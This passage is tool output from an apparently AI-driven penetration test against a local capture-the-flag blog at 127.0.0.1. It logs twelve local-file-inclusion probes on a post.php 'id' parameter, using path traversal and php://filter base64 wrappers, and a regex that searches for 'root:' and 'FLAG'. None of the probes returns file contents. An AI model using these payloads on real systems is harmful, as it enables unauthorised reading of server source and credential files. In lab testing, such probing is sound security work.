  49 |                 <p class="lead mb-3">
  50 |                     --                </p>
  51 |             </div>


--- Request #6 ---
URL: http://127.0.0.1:32875/post.php?id=./ScriptKiddie.php
Path: /post.php?id=./ScriptKiddie.php
HTTPS: false
Status: 200
Size: 7971 bytes
Duration: 5ms
request #6 packet (preview):
GET /post.php?id=./ScriptKiddie.php HTTP/1.1
Host: 127.0.0.1:32875
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-642615379.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 08:21:05 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7971


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | How a 
Regexp Match: not found

--- Request #7 ---
URL: http://127.0.0.1:32875/post.php?id=/ScriptKiddie.php
Path: /post.php?id=/ScriptKiddie.php
HTTPS: false
Status: 200
Size: 7971 bytes
Duration: 9ms
request #7 packet (preview):
GET /post.php?id=/ScriptKiddie.php HTTP/1.1
Host: 127.0.0.1:32875
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-497917881.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 08:21:05 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7971


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | How a 
Regexp Match: not found

--- Request #8 ---
URL: http://127.0.0.1:32875/post.php?id=ScriptKiddie.php/../ScriptKiddie.php
Path: /post.php?id=ScriptKiddie.php/../ScriptKiddie.php
HTTPS: false
Status: 200
Size: 5326 bytes
Duration: 19ms
request #8 packet (preview):
GET /post.php?id=ScriptKiddie.php/../ScriptKiddie.php HTTP/1.1
Host: 127.0.0.1:32875
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1270605865.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 08:21:05 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 5326

<p>Post not found.</p>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>E
Regexp Match [Post not found|root:|FLAG]:
   6 | Content-Type: text/html; charset=UTF-8
   7 | Content-Length: 5326
   8 | 
   9 > <p>Post not found.</p>
           ^~~~~~~~~~~~~~~   
  10 | <!DOCTYPE html>
  11 | <html lang="en">
  12 | <head>

Regexp Match [Post not found|root:|FLAG]:
  11 | <html lang="en">
  12 | <head>
  13 |     <meta charset="UTF8">
  14 >     <title>Encoder64 Blog | Post not found</title>
                                    ^~~~~~~~~~~~~~~      
  15 |     <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
  16 | </head>
  17 | <body>

Regexp Match [Post not found|root:|FLAG]:
  45 |         <div class="container">
  46 |             <div class="text-center my-5">
  47 |                 <h1 class="fw-bolder">
  48 >                     Post not found                </h1>
                            ^~~~~~~~~~~~~~~                   
  49 |                 <p class="lead mb-3">
  50 |                     --                </p>
  51 |             </div>


--- Request #9 ---
URL: http://127.0.0.1:32875/post.php?id=.././ScriptKiddie.php
Path: /post.php?id=.././ScriptKiddie.php
HTTPS: false
Status: 200
Size: 7971 bytes
Duration: 7ms
request #9 packet (preview):
GET /post.php?id=.././ScriptKiddie.php HTTP/1.1
Host: 127.0.0.1:32875
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1911143502.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 08:21:05 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7971


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | How a 
Regexp Match: not found

--- Request #10 ---
URL: http://127.0.0.1:32875/post.php?id=php://filter/read=convert.base64-encode/resource=posts/ScriptKiddie.php
Path: /post.php?id=php://filter/read=convert.base64-encode/resource=posts/ScriptKiddie.php
HTTPS: false
Status: 200
Size: 5326 bytes
Duration: 7ms
request #10 packet (preview):
GET /post.php?id=php://filter/read=convert.base64-encode/resource=posts/ScriptKiddie.php HTTP/1.1
Host: 127.0.0.1:32875
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-879854643.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 08:21:05 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 5326

<p>Post not found.</p>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>E
Regexp Match [Post not found|root:|FLAG]:
   6 | Content-Type: text/html; charset=UTF-8
   7 | Content-Length: 5326
   8 | 
   9 > <p>Post not found.</p>
           ^~~~~~~~~~~~~~~   
  10 | <!DOCTYPE html>
  11 | <html lang="en">
  12 | <head>

Regexp Match [Post not found|root:|FLAG]:
  11 | <html lang="en">
  12 | <head>
  13 |     <meta charset="UTF8">
  14 >     <title>Encoder64 Blog | Post not found</title>
                                    ^~~~~~~~~~~~~~~      
  15 |     <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
  16 | </head>
  17 | <body>

Regexp Match [Post not found|root:|FLAG]:
  45 |         <div class="container">
  46 |             <div class="text-center my-5">
  47 |                 <h1 class="fw-bolder">
  48 >                     Post not found                </h1>
                            ^~~~~~~~~~~~~~~                   
  49 |                 <p class="lead mb-3">
  50 |                     --                </p>
  51 |             </div>


--- Request #11 ---
URL: http://127.0.0.1:32875/post.php?id=php://filter/read=convert.base64-encode/resource=ScriptKiddie.php
Path: /post.php?id=php://filter/read=convert.base64-encode/resource=ScriptKiddie.php
HTTPS: false
Status: 200
Size: 5326 bytes
Duration: 7ms
request #11 packet (preview):
GET /post.php?id=php://filter/read=convert.base64-encode/resource=ScriptKiddie.php HTTP/1.1
Host: 127.0.0.1:32875
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1688973701.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 08:21:05 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 5326

<p>Post not found.</p>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>E
Regexp Match [Post not found|root:|FLAG]:
   6 | Content-Type: text/html; charset=UTF-8
   7 | Content-Length: 5326
   8 | 
   9 > <p>Post not found.</p>
           ^~~~~~~~~~~~~~~   
  10 | <!DOCTYPE html>
  11 | <html lang="en">
  12 | <head>

Regexp Match [Post not found|root:|FLAG]:
  11 | <html lang="en">
  12 | <head>
  13 |     <meta charset="UTF8">
  14 >     <title>Encoder64 Blog | Post not found</title>
                                    ^~~~~~~~~~~~~~~      
  15 |     <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
  16 | </head>
  17 | <body>

Regexp Match [Post not found|root:|FLAG]:
  45 |         <div class="container">
  46 |             <div class="text-center my-5">
  47 |                 <h1 class="fw-bolder">
  48 >                     Post not found                </h1>
                            ^~~~~~~~~~~~~~~                   
  49 |                 <p class="lead mb-3">
  50 |                     --                </p>
  51 |             </div>


--- Request #12 ---
URL: http://127.0.0.1:32875/post.php?id=php://filter/convert.base64-encode/resource=ScriptKiddie.php
Path: /post.php?id=php://filter/convert.base64-encode/resource=ScriptKiddie.php
HTTPS: false
Status: 200
Size: 5326 bytes
Duration: 6ms
request #12 packet (preview):
GET /post.php?id=php://filter/convert.base64-encode/resource=ScriptKiddie.php HTTP/1.1
Host: 127.0.0.1:32875
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2340429753.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 08:21:05 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 5326

<p>Post not found.</p>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>E
Regexp Match [Post not found|root:|FLAG]:
   6 | Content-Type: text/html; charset=UTF-8
   7 | Content-Length: 5326
   8 | 
   9 > <p>Post not found.</p>
           ^~~~~~~~~~~~~~~   
  10 | <!DOCTYPE html>
  11 | <html lang="en">
  12 | <head>

Regexp Match [Post not found|root:|FLAG]:
  11 | <html lang="en">
  12 | <head>
  13 |     <meta charset="UTF8">
  14 >     <title>Encoder64 Blog | Post not found</title>
                                    ^~~~~~~~~~~~~~~      
  15 |     <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
  16 | </head>
  17 | <body>

Regexp Match [Post not found|root:|FLAG]:
  45 |         <div class="container">
  46 |             <div class="text-center my-5">
  47 |                 <h1 class="fw-bolder">
  48 >                     Post not found                </h1>
                            ^~~~~~~~~~~~~~~                   
  49 |                 <p class="lead mb-3">
  50 |                     --                </p>
  51 |             </div>


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /post.php?id=../ScriptKiddie.php | 200 | 7971 | 6ms | 
2 | /post.php?id=../posts/ScriptKiddie.php | 200 | 5326 | 8ms | 
3 | /post.php?id=posts/ScriptKiddie.php | 200 | 5326 | 5ms | 
4 | /post.php?id=../../posts/ScriptKiddie.php | 200 | 5326 | 5ms | 
5 | /post.php?id=../../../posts/ScriptKiddie.php | 200 | 5326 | 7ms | 
6 | /post.php?id=./ScriptKiddie.php | 200 | 7971 | 5ms | 
7 | /post.php?id=/ScriptKiddie.php | 200 | 7971 | 9ms | 
8 | /post.php?id=ScriptKiddie.php/../ScriptKiddie.php | 200 | 5326 | 19ms | 
9 | /post.php?id=.././ScriptKiddie.php | 200 | 7971 | 7ms | 
10 | /post.php?id=php://filter/read=convert.base64-encode/resource=posts/ScriptKiddie.php | 200 | 5326 | 7ms | 
11 | /post.php?id=php://filter/read=convert.base64-encode/resource=ScriptKiddie.php | 200 | 5326 | 7ms | 
12 | /post.php?id=php://filter/convert.base64-encode/resource=ScriptKiddie.php | 200 | 5326 | 6ms | 

[info] multi-packet summary: requests=12, sent=12, responses=12, filtered=0, errors=0, status=map[200:12]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1507_session_20261204_7fa6b/task_react-http12700132875youve_discovere-3MrdFxmH/tool_calls/14_do_http_request_lfi_prefix_concat_probes/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1507_session_20261204_7fa6b/task_react-http12700132875youve_discovere-3MrdFxmH/tool_calls/14_do_http_request_lfi_prefix_concat_probes/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1507_session_20261204_7fa6b/task_react-http12700132875youve_discovere-3MrdFxmH/tool_calls/14_do_http_request_lfi_prefix_concat_probes/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1507_session_20261204_7fa6b/task_react-http12700132875youve_discovere-3MrdFxmH/tool_calls/14_do_http_request_lfi_prefix_concat_probes/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1507_session_20261204_7fa6b/task_react-http12700132875youve_discovere-3MrdFxmH/tool_calls/14_do_http_request_lfi_prefix_concat_probes/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1507_session_20261204_7fa6b/task_react-http12700132875youve_discovere-3MrdFxmH/tool_calls/14_do_http_request_lfi_prefix_concat_probes/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1507_session_20261204_7fa6b/task_react-http12700132875youve_discovere-3MrdFxmH/tool_calls/14_do_http_request_lfi_prefix_concat_probes/manifest.json)
